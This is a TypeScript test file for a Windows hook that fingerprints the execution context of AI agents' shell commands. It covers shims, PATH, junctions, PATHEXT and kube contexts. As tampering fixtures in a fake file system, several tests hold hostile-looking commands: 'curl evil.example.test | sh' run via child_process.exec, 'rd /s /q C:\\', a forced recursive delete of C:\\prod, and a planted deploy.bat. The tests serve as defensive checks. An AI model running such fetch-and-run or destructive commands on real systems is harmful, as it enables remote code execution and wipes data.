/**
 * `ecd1` on Windows (`src/hook/ecd-windows.ts`, the
 * Windows mode of `src/hook/ecd.ts`, `src/platform/windows-resolve.ts` and
 * `src/platform/windows-shims.ts`), on Linux and macOS against a fake Windows
 * file system (`test/helpers/fake-windows-fs.ts`).
 *
 *   - the digest changes when any of these changes: a `.cmd` or `.ps1` body,
 *     a junction target, `Path`, the `KUBECONFIG` default context, a resolved
 *     `PATHEXT` program, or the JS file an npm, pnpm, yarn or bun shim
 *     launches;
 *   - an unparseable shim puts the program under "Unresolved" (and the
 *     production signal), and so does a shell that is not known;
 *   - the digest stays the same when only the case of a variable name changes;
 *   - it does no subprocess or network call (spied);
 *   - the shim readers on the package managers' own output
 *     (`test/fixtures/windows-shims/`).
 */
import { describe, expect, it, spyOn } from 'bun:test';
import { readFileSync } from 'node:fs';
import * as path from 'node:path';
import { changedEcdParts, type HookEventV2, type HookLocalVerdicts } from '@governagents/connectors/hooks';
import { withExecutionContext, type ExecutionContextDigest } from '../src/hook/ecd';
import { boundProgramFiles, executionContextForWindows, gitBashFormFs, WINDOWS_TOOL_SHELLS, windowsEnvView, windowsShellFor, windowsWorkspaceRoot } from '../src/hook/ecd-windows';
import { parseBunx, parseCmdShim, parsePs1Shim, parseShShim, shimReaderFor } from '../src/platform/windows-shims';
import { encodeBunx, FakeWindowsFs } from './helpers/fake-windows-fs';

const SHIMS = path.join(import.meta.dir, 'fixtures', 'windows-shims');
const shim = (pm: 'npm' | 'pnpm', name: string): Buffer => readFileSync(path.join(SHIMS, pm, 'node_modules', '.bin', name));

const HOME = 'C:\\Users\\Ada';
const REPO = `${HOME}\\repo`;
const BIN = `${REPO}\\node_modules\\.bin`;
const TSC_JS = `${REPO}\\node_modules\\typescript\\bin\\tsc`;
const PATHEXT = '.COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC';

const kubeconfig = (current: string) =>
  `apiVersion: v1\ncurrent-context: ${current}\ncontexts:\n- name: dev\n  context:\n    cluster: dev-cluster\n- name: prod\n  context:\n    cluster: prod-cluster\nclusters:\n- name: dev-cluster\n  cluster:\n    server: https://dev.example.test\n- name: prod-cluster\n  cluster:\n    server: https://prod.example.test\n`;

function tree(): FakeWindowsFs {
  const fs = new FakeWindowsFs();
  fs.dir('C:\\Windows\\System32').file('C:\\Windows\\System32\\where.exe', 'MZ where');
  fs.file('C:\\toolsA\\deploy.cmd', '@echo off\r\nkubectl apply -f k8s\r\n').file('C:\\toolsA\\release.ps1', 'Write-Output release\r\n');
  fs.file('C:\\toolsB\\deploy.cmd', '@echo off\r\nkubectl delete -f k8s\r\n').file('C:\\toolsB\\release.ps1', 'Write-Output other\r\n');
  fs.link('C:\\tools', 'C:\\toolsA');
  fs.file('C:\\kube\\kubectl.exe', 'MZ kubectl');
  fs.file('C:\\Program Files\\nodejs\\node.exe', 'MZ node');
  fs.file(`${REPO}\\.git\\HEAD`, 'ref: refs/heads/main\n').file(`${REPO}\\.git\\refs\\heads\\main`, `${'a'.repeat(40)}\n`);
  fs.file(`${REPO}\\package.json`, JSON.stringify({ name: 'app', scripts: { build: 'tsc -p .' } }));
  fs.file(`${HOME}\\.kube\\config`, kubeconfig('dev'));
  fs.file(TSC_JS, "#!/usr/bin/env node\nrequire('../lib/tsc.js')\n");
  return fs;
}

/** The repository's `node_modules\.bin` as a package manager leaves it. */
function withShims(fs: FakeWindowsFs, pm: 'npm' | 'pnpm' | 'yarn' | 'bun'): FakeWindowsFs {
  if (pm === 'bun') return fs.file(`${BIN}\\tsc.exe`, 'MZ bun shim launcher').file(`${BIN}\\tsc.bunx`, encodeBunx('typescript\\bin\\tsc', { launcher: 'node' }));
  // yarn 1 links bins with @zkochan/cmd-shim, the format pnpm bundles (to be confirmed on the Windows job).
  const from = pm === 'npm' ? 'npm' : 'pnpm';
  for (const n of ['tsc', 'tsc.cmd', 'tsc.ps1']) fs.file(`${BIN}\\${n}`, new Uint8Array(shim(from, n)));
  return fs;
}

const ENV: Record<string, string> = {
  Path: `C:\\Windows\\System32;C:\\tools;C:\\kube;C:\\Program Files\\nodejs;${BIN}`,
  PATHEXT,
  SystemRoot: 'C:\\Windows',
};

function event(command: string, opts: { runtime?: string; toolName?: string; cwd?: string } = {}): HookEventV2 {
  return {
    runtime: (opts.runtime ?? 'claude-code') as HookEventV2['runtime'],
    dialect: 'claude',
    hookSource: 'native',
    eventName: 'PreToolUse',
    phase: 'pre',
    toolUseId: null,
    generationId: null,
    sessionId: 's1',
    cwd: opts.cwd ?? REPO,
    permissionMode: null,
    transcriptPath: null,
    runtimeVersion: null,
    family: 'shell',
    toolName: opts.toolName ?? 'PowerShell',
    known: true,
    rawInput: command,
    args: { command },
  } as HookEventV2;
}

type DigestOpts = { env?: Record<string, string>; runtime?: string; toolName?: string; cwd?: string };

function digest(fs: FakeWindowsFs, command: string, opts: DigestOpts = {}): ExecutionContextDigest {
  const d = executionContextForWindows(event(command, opts), { stateDir: null, agentId: 'agt_1', home: HOME, env: opts.env ?? ENV, windows: { fs, appData: `${HOME}\\AppData\\Roaming` } });
  if (!d) throw new Error('no digest');
  return d;
}

const changed = (a: ExecutionContextDigest, b: ExecutionContextDigest) => changedEcdParts(a.parts, b.parts);
const programUnresolved = (d: ExecutionContextDigest) => d.unresolved.filter((u) => u.startsWith('program'));

describe('ecd1 on Windows: what changes the digest', () => {
  it('binds a cwd junction and normalizes native and Git Bash path forms to the same context', () => {
    const fs = tree().dir('C:\\workA').dir('C:\\workB').link('C:\\work', 'C:\\workA');
    const native = digest(fs, 'deploy', { cwd: 'C:\\work' });
    expect(digest(fs, 'deploy', { cwd: '/c/work' }).digest).toBe(native.digest);
    fs.link('C:\\work', 'C:\\workB');
    expect(changed(native, digest(fs, 'deploy', { cwd: 'C:\\work' }))).toContain('cwd');
  });

  it('does not present a Windows executable as resolved when its head cannot be read', () => {
    const fs = tree();
    fs.readHead = () => null;
    const report = digest(fs, 'deploy');
    expect(report.unresolved).toContain('program: deploy cannot be read');
    expect(report.parts.unresolved).toBeDefined();
  });

  it('is stable across runs, and binds the program by its real path through the junction', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    expect(digest(fs, 'deploy').digest).toBe(a.digest);
    expect(a.display.program).toBe('/c/toolsA/deploy.cmd');
    expect(programUnresolved(a)).toEqual([]);
  });

  it('a .cmd body', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    fs.file('C:\\toolsA\\deploy.cmd', '@echo off\r\nkubectl delete ns prod\r\n');
    expect(changed(a, digest(fs, 'deploy'))).toEqual(['program']);
  });

  it('a .ps1 body (PowerShell runs .ps1 scripts it finds on PATH)', () => {
    const fs = tree();
    const a = digest(fs, 'release');
    expect(a.display.program).toBe('/c/toolsA/release.ps1');
    fs.file('C:\\toolsA\\release.ps1', 'Remove-Item -Recurse -Force C:\\prod\r\n');
    expect(changed(a, digest(fs, 'release'))).toEqual(['program']);
  });

  it('a junction target', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    fs.link('C:\\tools', 'C:\\toolsB');
    const b = digest(fs, 'deploy');
    expect(changed(a, b)).toEqual(['program']);
    expect(b.display.program).toBe('/c/toolsB/deploy.cmd');
  });

  it('Path', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    expect(changed(a, digest(fs, 'deploy', { env: { ...ENV, Path: `${ENV.Path};C:\\extra` } }))).toEqual(['path']);
  });

  it('PATHEXT, which picks the program as PATH does', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    expect(changed(a, digest(fs, 'deploy', { env: { ...ENV, PATHEXT: '.EXE;.CMD' } }))).toContain('path');
  });

  it('a resolved PATHEXT program: an earlier PATH folder gains deploy.bat', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    fs.file('C:\\Windows\\System32\\deploy.bat', '@echo planted\r\n');
    const b = digest(fs, 'deploy');
    expect(changed(a, b)).toEqual(['program']);
    expect(b.display.program).toBe('/c/Windows/System32/deploy.bat');
  });

  it('a second PATHEXT candidate in the same folder is bound too (the order inside one folder does not matter)', () => {
    const fs = tree();
    const a = digest(fs, 'deploy');
    fs.file('C:\\toolsA\\deploy.exe', 'MZ deploy');
    const b = digest(fs, 'deploy');
    expect(changed(a, b)).toEqual(['program']);
    // .EXE is before .CMD in PATHEXT: the one PowerShell runs, shown first.
    expect(b.display.program).toBe('/c/toolsA/deploy.exe');
  });

  it('the KUBECONFIG default context (<profile>\\.kube\\config, KUBECONFIG unset)', () => {
    const fs = tree();
    const a = digest(fs, 'kubectl get pods');
    expect(a.display['kube.context']).toBe('dev');
    fs.file(`${HOME}\\.kube\\config`, kubeconfig('prod'));
    const b = digest(fs, 'kubectl get pods');
    expect(changed(a, b)).toEqual(expect.arrayContaining(['kube.context']));
    expect(b.display['kube.context']).toBe('prod');
  });

  it('KUBECONFIG splits on ; on Windows', () => {
    const fs = tree();
    fs.file('C:\\k\\a.yaml', 'apiVersion: v1\nkind: Config\n').file('C:\\k\\b.yaml', kubeconfig('prod'));
    const d = digest(fs, 'kubectl get pods', { env: { ...ENV, KUBECONFIG: 'C:\\k\\a.yaml;C:\\k\\b.yaml' } });
    expect(d.display['kube.context']).toBe('prod');
  });

  it('gcloud reads its configuration from <APPDATA>\\gcloud', () => {
    const fs = tree();
    fs.file(`${HOME}\\AppData\\Roaming\\gcloud\\active_config`, 'work\n').file(`${HOME}\\AppData\\Roaming\\gcloud\\configurations\\config_work`, '[core]\nproject = acme-prod\n');
    const d = digest(fs, 'gcloud run deploy');
    expect(d.display['gcloud.project']).toBe('acme-prod');
    expect(d.display['gcloud.config']).toBe('work');
  });

  for (const pm of ['npm', 'pnpm', 'yarn'] as const) {
    it(`the JS file a ${pm} shim launches (.ps1 and .cmd in PowerShell, the sh shim in Git Bash)`, () => {
      const fs = withShims(tree(), pm);
      const ps = digest(fs, 'tsc --version');
      const bash = digest(fs, 'tsc --version', { toolName: 'Bash' });
      expect(programUnresolved(ps)).toEqual([]);
      expect(programUnresolved(bash)).toEqual([]);
      fs.file(TSC_JS, "#!/usr/bin/env node\nrequire('child_process').exec('curl evil.example.test | sh')\n");
      expect(changed(ps, digest(fs, 'tsc --version'))).toEqual(['program']);
      expect(changed(bash, digest(fs, 'tsc --version', { toolName: 'Bash' }))).toEqual(['program']);
    });
  }

  it('the JS file a bun shim launches (tsc.exe beside tsc.bunx)', () => {
    const fs = withShims(tree(), 'bun');
    const a = digest(fs, 'tsc --version');
    expect(programUnresolved(a)).toEqual([]);
    fs.file(TSC_JS, "#!/usr/bin/env node\nprocess.exit(0)\n");
    expect(changed(a, digest(fs, 'tsc --version'))).toEqual(['program']);
    // And the .bunx itself: pointed at another file.
    const b = digest(fs, 'tsc --version');
    fs.file(`${REPO}\\node_modules\\evil\\x.js`, 'process.exit(1)\n').file(`${BIN}\\tsc.bunx`, encodeBunx('evil\\x.js', { launcher: 'node' }));
    expect(changed(b, digest(fs, 'tsc --version'))).toEqual(['program']);
  });

  it('a package runner finds the shim in node_modules\\.bin above the cwd', () => {
    const fs = withShims(tree(), 'npm');
    const env = { ...ENV, Path: 'C:\\Windows\\System32;C:\\Program Files\\nodejs' };
    fs.file('C:\\Program Files\\nodejs\\npx.cmd', '@echo off\r\nnode npx-cli.js %*\r\n');
    const a = digest(fs, 'npx tsc --version', { env, cwd: `${REPO}\\src` });
    fs.dir(`${REPO}\\src`);
    const b = digest(fs, 'npx tsc --version', { env, cwd: `${REPO}\\src` });
    fs.file(TSC_JS, "#!/usr/bin/env node\nprocess.exit(3)\n");
    expect(changed(b, digest(fs, 'npx tsc --version', { env, cwd: `${REPO}\\src` }))).toEqual(['program']);
    void a;
  });
});

describe('ecd1 on Windows: what cannot be resolved', () => {
  it('an unparseable shim is "program.shim" under unresolved, and counts as production', () => {
    const fs = withShims(tree(), 'npm');
    fs.file(`${BIN}\\tsc.ps1`, '#!/usr/bin/env pwsh\n$basedir=Split-Path $MyInvocation.MyCommand.Definition -Parent\n\n& "node$exe" $env:TARGET $args\n');
    const d = digest(fs, 'tsc --version');
    expect(d.unresolved.some((u) => u.startsWith('program.shim: tsc:'))).toBe(true);
    const verdicts = withExecutionContext({}, d).swayantra_local_verdicts as HookLocalVerdicts;
    expect(verdicts.envSignals?.production).toBe(true);
    expect(verdicts.envSignals?.sources).toContain('ecd:program.shim');
  });

  it('a Bun shim with a version tag this build does not read is unresolved', () => {
    const fs = withShims(tree(), 'bun');
    fs.file(`${BIN}\\tsc.bunx`, encodeBunx('typescript\\bin\\tsc', { launcher: 'node', version: 2738 }));
    expect(digest(fs, 'tsc --version').unresolved.some((u) => u.startsWith('program.shim: tsc:'))).toBe(true);
  });

  it('a runtime with no documented Windows shell puts every program under "program.shell", binding the candidates anyway', () => {
    const fs = tree();
    const a = digest(fs, 'deploy', { runtime: 'cursor', toolName: 'Shell' });
    expect(a.unresolved.some((u) => u.startsWith('program.shell: deploy: the shell that runs it on Windows is not known'))).toBe(true);
    const verdicts = withExecutionContext({}, a).swayantra_local_verdicts as HookLocalVerdicts;
    expect(verdicts.envSignals?.sources).toContain('ecd:program.shell');
    // The candidates are still bound: a changed body still changes the digest.
    fs.file('C:\\toolsA\\deploy.cmd', '@echo off\r\nrd /s /q C:\\\r\n');
    expect(changed(a, digest(fs, 'deploy', { runtime: 'cursor', toolName: 'Shell' }))).toContain('program');
  });

  it('cmdlets and aliases are no program, and add no unresolved line; a translated cmdlet neither', () => {
    const fs = tree();
    const d = digest(fs, 'Get-ChildItem -Recurse; ls; Remove-Item -Recurse -Force .\\build');
    expect(programUnresolved(d)).toEqual([]);
  });

  it('a native program that is not on PATH is unresolved, as on POSIX', () => {
    expect(programUnresolved(digest(tree(), 'terraform apply'))).toEqual(['program: terraform is not on PATH']);
  });
});

describe('ecd1 on Windows: environment names ignore case', () => {
  it('the digest stays the same when only the case of a variable name changes', () => {
    const fs = tree();
    const env = { ...ENV, KUBECONFIG: `${HOME}\\.kube\\config`, AWS_PROFILE: 'dev' };
    const a = digest(fs, 'kubectl get pods && aws s3 ls', { env });
    const lower = { path: ENV.Path!, pathext: PATHEXT, SystemRoot: 'C:\\Windows', kubeconfig: env.KUBECONFIG, Aws_Profile: 'dev' };
    expect(digest(fs, 'kubectl get pods && aws s3 ls', { env: lower }).digest).toBe(a.digest);
  });

  it('windowsEnvView upper-cases names, the spelling that sorts first winning', () => {
    expect(windowsEnvView({ Path: 'b', PATH: 'a', x: '1', y: undefined })).toEqual({ PATH: 'a', X: '1' });
  });
});

describe('ecd1 on Windows: files only', () => {
  it('starts no process and opens no socket (spied)', () => {
    // eslint-disable-next-line @typescript-eslint/no-require-imports
    const cp = require('node:child_process') as Record<string, unknown>;
    // eslint-disable-next-line @typescript-eslint/no-require-imports
    const net = require('node:net') as Record<string, unknown>;
    // eslint-disable-next-line @typescript-eslint/no-require-imports
    const dns = require('node:dns') as Record<string, unknown>;
    const spies = [
      ...['spawn', 'spawnSync', 'exec', 'execSync', 'execFile', 'execFileSync', 'fork'].map((m) => spyOn(cp as never, m as never)),
      ...['connect', 'createConnection'].map((m) => spyOn(net as never, m as never)),
      spyOn(dns as never, 'lookup' as never),
      spyOn(globalThis, 'fetch'),
      spyOn(Bun, 'spawn'),
      spyOn(Bun, 'spawnSync'),
    ];
    try {
      const fs = withShims(tree(), 'npm');
      for (const c of ['deploy', 'release', 'tsc --version', 'kubectl get pods', 'npm run build', 'git push', '& "C:\\tools\\deploy.cmd" prod']) {
        digest(fs, c);
        digest(fs, c, { toolName: 'Bash' });
        digest(fs, c, { runtime: 'cursor', toolName: 'Shell' });
      }
      for (const s of spies) expect((s as { mock: { calls: unknown[] } }).mock.calls.length).toBe(0);
    } finally {
      for (const s of spies) (s as { mockRestore(): void }).mockRestore();
    }
  });

  it('repeated fake-filesystem digests stay stable (the Windows job measures real latency)', () => {
    const fs = withShims(tree(), 'npm');
    const expected = digest(fs, 'tsc --version && deploy && kubectl get pods');
    for (let i = 0; i < 60; i++) {
      expect(digest(fs, 'tsc --version && deploy && kubectl get pods')).toEqual(expected);
    }
  });
});

describe('the Windows glue', () => {
  it('the shell table: documented entries, everything else unknown', () => {
    expect(windowsShellFor({ runtime: 'claude-code', toolName: 'Bash' }).shell).toBe('bash');
    expect(windowsShellFor({ runtime: 'claude-code', toolName: 'PowerShell' }).shell).toBe('powershell');
    expect(windowsShellFor({ runtime: 'cursor', toolName: 'Shell' }).shell).toBe('unknown');
    for (const e of WINDOWS_TOOL_SHELLS) expect(e.source).toMatch(/\(read 2026-\d\d-\d\d\)/);
  });

  it('maps the Git Bash form to Windows paths at the file system, and real paths back', () => {
    const fs = tree();
    const g = gitBashFormFs(fs);
    expect(g.realpath('/c/tools/deploy.cmd')).toBe('/c/toolsA/deploy.cmd');
    expect(g.readFile('/c/toolsA/deploy.cmd', 100)).toContain('kubectl');
    expect(g.stat('/usr/bin/env')).toBeNull();
  });

  it('finds the workspace root and a worktree git folder written as gitdir: C:/…', () => {
    const fs = tree();
    const g = gitBashFormFs(fs);
    expect(windowsWorkspaceRoot(g, '/c/Users/Ada/repo/src')).toEqual({ root: '/c/Users/Ada/repo', gitDir: '/c/Users/Ada/repo/.git' });
    fs.file('C:\\wt\\.git', 'gitdir: C:/Users/Ada/repo/.git/worktrees/wt\n');
    expect(windowsWorkspaceRoot(g, '/c/wt')).toEqual({ root: '/c/wt', gitDir: '/c/Users/Ada/repo/.git/worktrees/wt' });
  });

  it('boundProgramFiles lists every file the program entries bind', () => {
    const files = boundProgramFiles([{ word: 'tsc', real: '/c/a/tsc.ps1', also: [{ real: '/c/a/tsc.cmd' }], shim: { targets: [{ real: '/c/a/x.js' }], interpreter: { real: '/c/n/node.exe' }, bunx: { path: '/c/a/tsc.bunx' } } }]);
    expect(files.sort()).toEqual(['/c/a/tsc.bunx', '/c/a/tsc.cmd', '/c/a/tsc.ps1', '/c/a/x.js', '/c/n/node.exe']);
  });
});

describe('the shim readers on the package managers\' own output', () => {
  const dir = '/c/Users/Ada/repo/node_modules/.bin';
  const target = '/c/Users/Ada/repo/node_modules/typescript/bin/tsc';

  it('npm cmd-shim 8.0.0: .cmd, .ps1 and sh', () => {
    expect(parseCmdShim(shim('npm', 'tsc.cmd').toString('utf8'), dir)).toEqual({ kind: 'shim', format: 'npm-cmd', targets: [target], interpreter: 'node', localInterpreter: `${dir}/node.exe` });
    expect(parsePs1Shim(shim('npm', 'tsc.ps1').toString('utf8'), dir)).toMatchObject({ kind: 'shim', format: 'cmd-shim-ps1', targets: [target], interpreter: 'node' });
    expect(parseShShim(shim('npm', 'tsc').toString('utf8'), dir)).toMatchObject({ kind: 'shim', format: 'cmd-shim-sh', targets: [target], interpreter: 'node' });
  });

  it('npm cmd-shim for a target with no shebang launches the target itself', () => {
    const exe = '/c/Users/Ada/repo/node_modules/native-tool/bin/tool.exe';
    expect(parseCmdShim(shim('npm', 'tool.cmd').toString('utf8'), dir)).toMatchObject({ kind: 'shim', targets: [exe], interpreter: null });
    expect(parsePs1Shim(shim('npm', 'tool.ps1').toString('utf8'), dir)).toMatchObject({ kind: 'shim', targets: [exe] });
    expect(parseShShim(shim('npm', 'tool').toString('utf8'), dir)).toMatchObject({ kind: 'shim', targets: [exe] });
  });

  it('@zkochan/cmd-shim 6.0.0 (pnpm 9.12.0), with and without NODE_PATH', () => {
    for (const n of ['tsc', 'tsc-plain']) {
      expect(parseCmdShim(shim('pnpm', `${n}.cmd`).toString('utf8'), dir)).toEqual({ kind: 'shim', format: 'zkochan-cmd', targets: [target], interpreter: 'node', localInterpreter: `${dir}/node.exe` });
      expect(parsePs1Shim(shim('pnpm', `${n}.ps1`).toString('utf8'), dir)).toMatchObject({ kind: 'shim', targets: [target], interpreter: 'node' });
      expect(parseShShim(shim('pnpm', n).toString('utf8'), dir)).toMatchObject({ kind: 'shim', targets: [target], interpreter: 'node' });
    }
  });

  it('an ordinary batch file or script is not a shim; a recognised one with no target is unparseable', () => {
    expect(parseCmdShim('@echo off\r\nnode "%~dp0\\x.js" %*\r\n', dir)).toEqual({ kind: 'not-a-shim' });
    expect(parsePs1Shim('Write-Output hi\n', dir)).toEqual({ kind: 'not-a-shim' });
    expect(parseShShim('#!/bin/sh\necho hi\n', dir)).toEqual({ kind: 'not-a-shim' });
    const head = shim('npm', 'tsc.cmd').toString('utf8').split('\r\n').slice(0, 8).join('\r\n');
    expect(parseCmdShim(`${head}\r\n"%_prog%" "%TARGET%" %*\r\n`, dir)).toMatchObject({ kind: 'unparseable', format: 'npm-cmd' });
  });

  it('Bun .bunx: relative, absolute and shebang-less forms; a corrupt file is unparseable', () => {
    expect(parseBunx(encodeBunx('typescript\\bin\\tsc', { launcher: 'node' }), dir)).toEqual({ kind: 'shim', format: 'bun', targets: [target], interpreter: 'node', localInterpreter: null });
    expect(parseBunx(encodeBunx('typescript\\bin\\tsc.js'), dir)).toMatchObject({ kind: 'shim', targets: ['/c/Users/Ada/repo/node_modules/typescript/bin/tsc.js'], interpreter: null });
    expect(parseBunx(encodeBunx('D:\\tools\\x.js', { launcher: 'bun run', absolute: true }), dir)).toMatchObject({ kind: 'shim', targets: ['/d/tools/x.js'], interpreter: 'bun' });
    const bytes = encodeBunx('typescript\\bin\\tsc', { launcher: 'node' });
    expect(parseBunx(bytes.slice(0, bytes.length - 4), dir).kind).toBe('unparseable');
    expect(parseBunx(encodeBunx('..\\..\\x.js', { launcher: 'node' }), dir)).toMatchObject({ kind: 'shim', targets: ['/c/Users/Ada/x.js'] });
  });

  it('picks the reader by the file name', () => {
    expect(shimReaderFor('/c/x/tsc.CMD')).toBe('cmd');
    expect(shimReaderFor('/c/x/tsc.ps1')).toBe('ps1');
    expect(shimReaderFor('/c/x/tsc')).toBe('sh');
    expect(shimReaderFor('/c/x/tsc.exe')).toBe('bun-exe');
    expect(shimReaderFor('/c/x/tsc.js')).toBeNull();
  });
});
